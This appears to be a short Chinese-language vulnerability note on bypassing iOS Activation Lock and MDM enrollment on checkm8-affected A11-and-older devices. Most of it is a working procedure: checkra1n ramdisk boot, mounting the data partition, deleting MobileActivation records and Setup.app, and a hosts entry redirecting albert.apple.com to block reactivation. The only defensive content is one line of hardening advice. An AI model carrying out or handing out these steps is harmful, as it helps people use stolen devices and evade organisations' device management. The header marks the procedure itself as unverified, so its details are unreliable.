---
title: [iOS] 激活锁与 MDM 绕过（checkm8 设备）
cve: -
severity: medium
cvss: 6.5
product: A11 及以下 iPhone / iPad
verified: false
sources: 公开资料整理（厂商公告 / 公开分析）
---

## 一句话
checkm8 是 bootrom 级漏洞，可以在不进入 iOS 的情况下直接操作 NAND，绕开激活锁与 MDM 描述文件。

## 两条路线
```
1  checkra1n + 删除 Setup.app + 改 MobileActivation 状态
2  palera1n + 直接 patch activation record
```

## 用到的工具
```
checkra1n / palera1n    越狱
ssh ramdisk             进 ramdisk 后 ssh
irecovery               底层通信
```

## 具体步骤（checkra1n 路线）
```bash
# 1 进 DFU，跑 checkra1n 到 ramdisk 模式
checkra1n -c -v

# 2 挂载 data 分区
mount -o rw /dev/disk0s1s2 /mnt2

# 3 删激活相关记录
rm -rf /mnt2/mobile/Library/Caches/com.apple.MobileActivation*
rm -rf /mnt2/mobile/Library/Preferences/com.apple.MobileActivation*

# 4 删 Setup.app
rm -rf /mnt2/Applications/Setup.app

# 5 改 hosts 阻止重新激活
echo "127.0.0.1 albert.apple.com" >> /mnt2/etc/hosts
```

## 限制
```
只能 A11 及以下
iOS 15+ 的 activation 逻辑更严，成功率下降
绕过激活锁后不能打电话 / 用蜂窝
MDM 描述文件在 data 分区，删掉即可
```

## 加固建议
```
企业设备：开启「查找我的 iPhone」+ MDM 强制
```
